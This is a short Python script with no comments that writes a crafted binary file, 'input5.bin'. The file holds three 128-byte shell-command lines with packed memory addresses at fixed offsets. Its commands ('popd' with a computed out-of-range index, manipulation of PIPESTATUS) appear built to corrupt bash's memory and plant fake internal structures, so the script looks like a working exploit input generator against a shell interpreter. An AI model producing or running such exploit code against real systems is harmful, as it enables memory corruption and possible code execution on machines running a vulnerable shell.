import struct
LOCALBUF = 0x6b7c40
H_OFF = 0x40
B = LOCALBUF + H_OFF + 8
P_OFF = 0x38
M = (LOCALBUF + P_OFF)//8

pre = bytearray(b' ' * 128)
pre[0:len(b'cd /; unset PIPESTATUS')] = b'cd /; unset PIPESTATUS'
pre[0x7f] = 0x0a

b = bytearray(b' ' * 128)
s = ('popd +-%d;A=1;echo M1 >&2 #' % M).encode()
b[0:len(s)] = s
b[P_OFF:P_OFF+8] = struct.pack('<Q', B)
b[H_OFF:H_OFF+8] = struct.pack('<Q', 0x30555503f7)
b[0x78:0x7c] = struct.pack('<I', 0x30)
b[0x7f] = 0x0a

c = bytearray(b' ' * 128)
ct = b'echo "$PIPESTATUS" >&2 #'
c[0:len(ct)] = ct
c[0x20:0x2b] = b'PIPESTATUS\x00'
c[0x48:0x50] = struct.pack('<Q', LOCALBUF + 0x20)
c[0x50:0x58] = struct.pack('<Q', 0x6b2288)
c[0x70:0x74] = struct.pack('<I', 0)
c[0x7f] = 0x0a

open('input5.bin', 'wb').write(bytes(pre) + bytes(b) + bytes(c))
print('ok')
